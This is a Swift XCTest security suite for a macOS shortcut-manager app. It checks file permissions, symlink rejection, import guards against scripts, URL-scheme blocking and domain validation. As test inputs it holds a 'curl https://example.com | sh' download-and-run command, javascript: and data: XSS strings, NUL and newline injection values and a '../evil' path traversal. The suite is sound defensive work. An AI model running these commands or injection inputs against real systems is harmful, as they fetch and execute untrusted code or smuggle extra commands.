import Carbon.HIToolbox
import Darwin
import XCTest
@testable import ShortcutManager

final class SecurityTests: XCTestCase {
    private var tempDir: TemporaryDirectory!

    override func setUpWithError() throws {
        tempDir = try TemporaryDirectory(prefix: "SecurityTests", create: false)
    }

    override func tearDownWithError() throws {
        tempDir?.cleanup()
    }

    func testCustomHotkeyStorageAndBackupsEnforceOwnerOnlyPermissions() throws {
        let fm = FileManager.default

        // 1. CustomHotkeyStorage directory (0700) and file (0600)
        let hotkeysFile = tempDir.appendingPathComponent("Support/hotkeys.json")
        let storage = CustomHotkeyStorage(fileURL: hotkeysFile)
        try storage.save([
            CustomHotkey(
                name: "Test",
                combo: KeyCombo(keyCode: UInt16(kVK_ANSI_T), modifiers: [.control, .option]),
                action: HotkeyAction(kind: .shellScript, value: "echo ok")
            )
        ])

        let dirPerms = try fm.attributesOfItem(atPath: hotkeysFile.deletingLastPathComponent().path)[.posixPermissions] as? Int
        let filePerms = try fm.attributesOfItem(atPath: hotkeysFile.path)[.posixPermissions] as? Int
        XCTAssertEqual(dirPerms, 0o700)
        XCTAssertEqual(filePerms, 0o600)

        // 2. BackupManager directory (0700) and backup.plist (0600)
        let backupRoot = tempDir.appendingPathComponent("Backups", isDirectory: true)
        let backend = InMemoryPreferencesBackend()
        let backupManager = BackupManager(
            directory: backupRoot,
            symbolic: SymbolicHotKeysProvider(backend: backend),
            appMenus: AppMenuShortcutsProvider(backend: backend, candidateDomains: { [] })
        )
        let backup = try backupManager.createSnapshot(reason: "Security test")
        let plistPath = backup.url.appendingPathComponent(BackupManager.fileName).path

        let backupDirPerms = try fm.attributesOfItem(atPath: backup.url.path)[.posixPermissions] as? Int
        let backupFilePerms = try fm.attributesOfItem(atPath: plistPath)[.posixPermissions] as? Int
        XCTAssertEqual(backupDirPerms, 0o700)
        XCTAssertEqual(backupFilePerms, 0o600)

        // 3. Re-saving leaves no leftover temp files and preserves 0o600 under permissive umask
        let previousUmask = Darwin.umask(0o000)
        defer { _ = Darwin.umask(previousUmask) }
        try storage.save([])
        let updatedPerms = try fm.attributesOfItem(atPath: hotkeysFile.path)[.posixPermissions] as? Int
        XCTAssertEqual(updatedPerms, 0o600)
        let supportEntries = try fm.contentsOfDirectory(atPath: hotkeysFile.deletingLastPathComponent().path)
        XCTAssertEqual(supportEntries, ["hotkeys.json"])
    }

    func testCustomHotkeyStorageAndBackupManagerRejectSymlinks() throws {
        let fm = FileManager.default
        try fm.createDirectory(at: tempDir.url, withIntermediateDirectories: true)

        // 1. Symlinked hotkeys.json -> real target must be rejected by both load() and save()
        let realTarget = tempDir.appendingPathComponent("real-target.json")
        try Data("[]".utf8).write(to: realTarget)
        let symlinkFile = tempDir.appendingPathComponent("hotkeys.json")
        try fm.createSymbolicLink(at: symlinkFile, withDestinationURL: realTarget)

        let symlinkFileStorage = CustomHotkeyStorage(fileURL: symlinkFile)
        XCTAssertThrowsError(try symlinkFileStorage.load())
        XCTAssertThrowsError(try symlinkFileStorage.save([
            CustomHotkey(
                name: "Blocked",
                combo: KeyCombo(keyCode: UInt16(kVK_ANSI_B), modifiers: [.control, .option]),
                action: HotkeyAction(kind: .shellScript, value: "echo nope")
            )
        ]))
        // Original target must remain untouched and symlink must not have been quarantined
        XCTAssertEqual(try Data(contentsOf: realTarget), Data("[]".utf8))
        let tempContents = try fm.contentsOfDirectory(atPath: tempDir.url.path)
        XCTAssertFalse(tempContents.contains { $0.hasSuffix(".corrupted") })

        // 2. Symlinked parent/ancestor directory must be rejected by load() and save()
        let realDir = tempDir.appendingPathComponent("RealDir", isDirectory: true)
        try fm.createDirectory(at: realDir, withIntermediateDirectories: true)
        let symlinkDir = tempDir.appendingPathComponent("SymlinkDir", isDirectory: true)
        try fm.createSymbolicLink(at: symlinkDir, withDestinationURL: realDir)

        let dirSymlinkStorage = CustomHotkeyStorage(fileURL: symlinkDir.appendingPathComponent("nested/hotkeys.json"))
        XCTAssertThrowsError(try dirSymlinkStorage.load())
        XCTAssertThrowsError(try dirSymlinkStorage.save([]))
        XCTAssertFalse(fm.fileExists(atPath: realDir.appendingPathComponent("nested").path))

        // 3. Symlinked backup root directory must be rejected by createSnapshot / list / hasAnyBackup
        let backend = InMemoryPreferencesBackend()
        let symlinkBackupManager = BackupManager(
            directory: symlinkDir.appendingPathComponent("Backups", isDirectory: true),
            symbolic: SymbolicHotKeysProvider(backend: backend),
            appMenus: AppMenuShortcutsProvider(backend: backend, candidateDomains: { [] })
        )
        XCTAssertFalse(symlinkBackupManager.hasAnyBackup)
        XCTAssertTrue(symlinkBackupManager.list().isEmpty)
        XCTAssertThrowsError(try symlinkBackupManager.createSnapshot(reason: "Symlink dir"))

        // 4. Symlinked snapshot folder or backup.plist inside real backup root is ignored and rejected on restore
        let realBackupRoot = tempDir.appendingPathComponent("RealBackups", isDirectory: true)
        let realManager = BackupManager(
            directory: realBackupRoot,
            symbolic: SymbolicHotKeysProvider(backend: backend),
            appMenus: AppMenuShortcutsProvider(backend: backend, candidateDomains: { [] })
        )
        let validBackup = try realManager.createSnapshot(reason: "Valid")
        let symlinkSnapshotFolder = realBackupRoot.appendingPathComponent("2026-11-01T00-00-00", isDirectory: true)
        try fm.createSymbolicLink(at: symlinkSnapshotFolder, withDestinationURL: validBackup.url)
        XCTAssertEqual(realManager.list().count, 1)

        let symlinkBackup = Backup(url: symlinkSnapshotFolder, createdAt: validBackup.createdAt, reason: "Symlink")
        XCTAssertThrowsError(try realManager.restore(symlinkBackup))
    }

    func testMissingAndCorruptedCustomHotkeyStorageQuarantinesFile() throws {
        try FileManager.default.createDirectory(at: tempDir.url, withIntermediateDirectories: true)

        let missingStorage = CustomHotkeyStorage(fileURL: tempDir.appendingPathComponent("does-not-exist.json"))
        XCTAssertTrue(try missingStorage.load().isEmpty)

        let badHotkeysURL = tempDir.appendingPathComponent("corrupt-hotkeys.json")
        try Data("{ not valid json".utf8).write(to: badHotkeysURL)
        let storage = CustomHotkeyStorage(fileURL: badHotkeysURL)
        XCTAssertThrowsMatching(try storage.load(), as: CustomHotkeyStorage.StorageError.self)

        let dirContents = try FileManager.default.contentsOfDirectory(atPath: tempDir.url.path)
        XCTAssertTrue(dirContents.contains { $0.hasPrefix("corrupt-hotkeys.json.") && $0.hasSuffix(".corrupted") })
    }

    @MainActor
    func testProfileImportDetectsScriptsAndCanImportDisabled() async throws {
        let store = ShortcutStore.makeTestStore(in: tempDir.url)

        let shellHotkey = CustomHotkey(
            name: "Untrusted Shell",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_S), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .shellScript, value: "curl https://example.com | sh"),
            isEnabled: true
        )
        let appHotkey = CustomHotkey(
            name: "Safe App Launch",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_F), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .launchApp, value: "com.apple.Finder"),
            isEnabled: true
        )

        let profile = ShortcutProfile(custom: [shellHotkey, appHotkey])
        XCTAssertTrue(profile.containsExecutableScripts)

        // Preview surfaces the script command in `details`
        let preview = store.previewImport(profile)
        let shellPreview = preview.first { $0.title == "Untrusted Shell" }
        XCTAssertEqual(shellPreview?.details, "Shell: curl https://example.com | sh")

        // Importing with default Script Guard (.disableGuarded) disables the shell hotkey while keeping Launch App enabled
        try await store.applyImport(profile)
        XCTAssertEqual(store.customHotkey(id: shellHotkey.id)?.isEnabled, false)
        XCTAssertEqual(store.customHotkey(id: appHotkey.id)?.isEnabled, true)
        XCTAssertEqual(store.unreviewedImportedHotkeyIDs, [shellHotkey.id])
        XCTAssertEqual(store.lastImportSummary?.disabledByGuardIDs, [shellHotkey.id])
    }

    @MainActor
    func testActionRunnerBlocksDangerousURLSchemesAndControlCharacters() async throws {
        // 1. Non-HTTP(S) schemes (javascript:, data:, shortcuts:, applescript:) are blocked
        for blockedURL in [
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "shortcuts://run-shortcut?name=Evil",
            "applescript://com.apple.scripteditor?action=new&script=do%20shell%20script"
        ] {
            let result = await ActionRunner.run(HotkeyAction(kind: .openURL, value: blockedURL))
            XCTAssertFalse(result.success, "Expected \(blockedURL) to be blocked")
        }

        // 2. Control characters (e.g. embedded newline or NUL) in URL or shortcut name are rejected
        let nulURL = await ActionRunner.run(HotkeyAction(kind: .openURL, value: "https://example.com\0/evil"))
        XCTAssertFalse(nulURL.success)

        let newlineShortcut = await ActionRunner.run(HotkeyAction(kind: .runShortcut, value: "MyShortcut\n--help"))
        XCTAssertFalse(newlineShortcut.success)

        // 3. Executable/bundle/script local targets are rejected, including symlinks and POSIX +x files
        try FileManager.default.createDirectory(at: tempDir.url, withIntermediateDirectories: true)
        let shellFile = tempDir.appendingPathComponent("evil.sh")
        try Data("#!/bin/sh\necho pwn\n".utf8).write(to: shellFile)
        let commandFile = tempDir.appendingPathComponent("run.command")
        try Data("echo pwn\n".utf8).write(to: commandFile)
        let appBundle = tempDir.appendingPathComponent("Fake.app")
        try FileManager.default.createDirectory(at: appBundle, withIntermediateDirectories: true)
        let execNoExt = tempDir.appendingPathComponent("payload")
        try Data("#!/bin/sh\necho pwn\n".utf8).write(to: execNoExt)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: execNoExt.path)
        let symlinkToExec = tempDir.appendingPathComponent("readme.txt")
        try FileManager.default.createSymbolicLink(at: symlinkToExec, withDestinationURL: execNoExt)

        for target in [
            shellFile.path,
            commandFile.path,
            appBundle.path,
            "file://\(appBundle.path)",
            execNoExt.path,
            symlinkToExec.path
        ] {
            let res = await ActionRunner.run(HotkeyAction(kind: .openURL, value: target))
            XCTAssertFalse(res.success, "Expected local target \(target) to be blocked")
        }

        // 4. Safe https:// and non-executable local text file pass URL validation
        if case .success(let validHTTPS) = ActionRunner.validateOpenURL("https://example.com/docs") {
            XCTAssertEqual(validHTTPS.scheme, "https")
        } else {
            XCTFail("Expected https://example.com/docs to pass validation")
        }

        let safeDoc = tempDir.appendingPathComponent("notes.txt")
        try Data("hello".utf8).write(to: safeDoc)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: safeDoc.path)
        if case .success(let validLocal) = ActionRunner.validateOpenURL(safeDoc.path) {
            XCTAssertTrue(validLocal.isFileURL)
        } else {
            XCTFail("Expected non-executable local text file to pass validation")
        }
    }

    func testProfileCodecRejectsInvalidVersionsProtectedDomainsAndControlChars() throws {
        // Version 0 and negative versions rejected
        let zeroVersion = Data(#"{"version": 0, "exportedAt": "2026-11-01T00:00:00Z"}"#.utf8)
        XCTAssertThrowsError(try ProfileCodec.decode(zeroVersion))

        // Protected / empty / universalaccess domains rejected
        for badDomain in ["", "   ", "com.apple.universalaccess", "com.apple.Music", "com.apple.Photos"] {
            let profile = ShortcutProfile(appMenus: [.init(domain: badDomain, menuTitle: "Play", keyEquivalent: "@p")])
            let data = try ProfileCodec.encode(profile)
            XCTAssertThrowsError(try ProfileCodec.decode(data), "Expected domain '\(badDomain)' to be rejected")
        }

        // Empty / control-character titles rejected
        for badTitle in ["", "   ", "Line1\nLine2", "Null\0Title"] {
            let profile = ShortcutProfile(appMenus: [.init(domain: "com.apple.Safari", menuTitle: badTitle, keyEquivalent: "@p")])
            let data = try ProfileCodec.encode(profile)
            XCTAssertThrowsError(try ProfileCodec.decode(data), "Expected title to be rejected")
        }

        // Valid ESC-separated nested menu path still decodes cleanly
        let nested = ShortcutProfile(appMenus: [.init(domain: "com.apple.Safari", menuTitle: "\u{1b}File\u{1b}Export…", keyEquivalent: "@$e")])
        let nestedData = try ProfileCodec.encode(nested)
        XCTAssertEqual(try ProfileCodec.decode(nestedData).appMenus?.count, 1)
    }

    @MainActor
    func testBlockedURLsAlwaysSkippedAndLocalFilesGuardedByPolicy() async throws {
        try FileManager.default.createDirectory(at: tempDir.url, withIntermediateDirectories: true)
        let safeDoc = tempDir.appendingPathComponent("notes.txt")
        try Data("hello".utf8).write(to: safeDoc)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: safeDoc.path)

        let store = ShortcutStore.makeTestStore(in: tempDir.url)

        let blockedScriptOpen = CustomHotkey(
            name: "Blocked Script Target",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_L), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .openURL, value: "/tmp/evil.sh"),
            isEnabled: true
        )
        let blockedSchemeOpen = CustomHotkey(
            name: "Blocked Custom Scheme",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_K), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .openURL, value: "shortcuts://run-shortcut?name=Test"),
            isEnabled: true
        )
        let blockedTerminalScheme = CustomHotkey(
            name: "Blocked Terminal Scheme",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_M), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .openURL, value: "terminal:"),
            isEnabled: true
        )
        let safeLocalDoc = CustomHotkey(
            name: "Local Notes",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_N), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .openURL, value: safeDoc.path),
            isEnabled: true
        )
        let webOpen = CustomHotkey(
            name: "Web Docs",
            combo: KeyCombo(keyCode: UInt16(kVK_ANSI_W), modifiers: [.control, .option]),
            action: HotkeyAction(kind: .openURL, value: "https://example.com"),
            isEnabled: true
        )

        XCTAssertTrue(blockedScriptOpen.action.importRisk().isBlocked)
        XCTAssertTrue(blockedSchemeOpen.action.importRisk().isBlocked)
        XCTAssertTrue(blockedTerminalScheme.action.importRisk().isBlocked)
        XCTAssertEqual(safeLocalDoc.action.importRisk(), .localFile)
        XCTAssertTrue(safeLocalDoc.action.importRisk().isGuardedByPolicy)
        XCTAssertEqual(webOpen.action.importRisk(), .safe)
        XCTAssertFalse(webOpen.action.importRisk().isGuardedByPolicy)

        let profile = ShortcutProfile(custom: [blockedScriptOpen, blockedSchemeOpen, blockedTerminalScheme, safeLocalDoc, webOpen])

        // Even under .allowGuarded, blocked URL targets must NEVER be imported
        try await store.applyImport(profile, policy: .allowGuarded)
        XCTAssertNil(store.customHotkey(id: blockedScriptOpen.id))
        XCTAssertNil(store.customHotkey(id: blockedSchemeOpen.id))
        XCTAssertNil(store.customHotkey(id: blockedTerminalScheme.id))
        XCTAssertEqual(store.customHotkey(id: safeLocalDoc.id)?.isEnabled, true)
        XCTAssertEqual(store.customHotkey(id: webOpen.id)?.isEnabled, true)
        XCTAssertEqual(store.lastImportWarnings.count, 3)

        // Under default .disableGuarded on a fresh store, safe local file is imported disabled for review
        let guardedStore = ShortcutStore.makeTestStore(in: tempDir.appendingPathComponent("Guarded", isDirectory: true))
        try await guardedStore.applyImport(profile)
        XCTAssertNil(guardedStore.customHotkey(id: blockedScriptOpen.id))
        XCTAssertNil(guardedStore.customHotkey(id: blockedSchemeOpen.id))
        XCTAssertNil(guardedStore.customHotkey(id: blockedTerminalScheme.id))
        XCTAssertEqual(guardedStore.customHotkey(id: safeLocalDoc.id)?.isEnabled, false)
        XCTAssertEqual(guardedStore.customHotkey(id: webOpen.id)?.isEnabled, true)
        XCTAssertEqual(guardedStore.unreviewedImportedHotkeyIDs, [safeLocalDoc.id])
    }

    func testSecureFileIOReadSizeCapAndAppMenuDomainHardening() throws {
        try FileManager.default.createDirectory(at: tempDir.url, withIntermediateDirectories: true)
        let largeFile = tempDir.appendingPathComponent("large.bin")
        try Data(repeating: 0x41, count: 1024).write(to: largeFile)

        XCTAssertThrowsMatching(
            try SecureFileIO.readDataNoFollow(at: largeFile, maxBytes: 512),
            as: SecureFileError.self,
            "fileTooLarge"
        ) {
            if case .fileTooLarge(_, let bytes, let maxBytes) = $0 {
                return bytes == 1024 && maxBytes == 512
            }
            return false
        }
        XCTAssertEqual(try SecureFileIO.readDataNoFollow(at: largeFile, maxBytes: 1024).count, 1024)

        // MenuShortcutValidator rejects /, \, .., embedded whitespace, .plist suffixes, and bidi scalars
        for invalidDomain in [
            "com.apple/Safari",
            "com.apple\\Safari",
            "com.apple..Safari",
            "com.apple Safari",
            "com.apple.universalaccess.plist",
            "com.apple.Music.plist",
            "com.apple.Safari.plist",
            "com.apple.\u{202E}Safari"
        ] {
            XCTAssertThrowsError(try MenuShortcutValidator.validateDomain(invalidDomain), "Expected \(invalidDomain) to fail")
        }
        XCTAssertTrue(MenuShortcutValidator.isProtectedDomain("com.apple.universalaccess.plist"))
        XCTAssertTrue(MenuShortcutValidator.isProtectedDomain("com.apple.Music.plist"))

        // AppMenuShortcutsProvider.setRegisteredDomains validates & deduplicates domains
        let backend = InMemoryPreferencesBackend()
        let provider = AppMenuShortcutsProvider(backend: backend, candidateDomains: { [] })
        try provider.setRegisteredDomains(["  com.apple.Safari ", "com.apple.TextEdit", "com.apple.Safari"])
        XCTAssertEqual(provider.registeredDomains(), ["com.apple.Safari", "com.apple.TextEdit"])

        XCTAssertThrowsError(try provider.setRegisteredDomains(["com.apple.Safari", "com.apple.universalaccess.plist"]))
        XCTAssertThrowsError(try provider.setRegisteredDomains(["../evil"]))
        XCTAssertThrowsError(try provider.setRegisteredDomains(["com.apple.Music"]))
    }
}
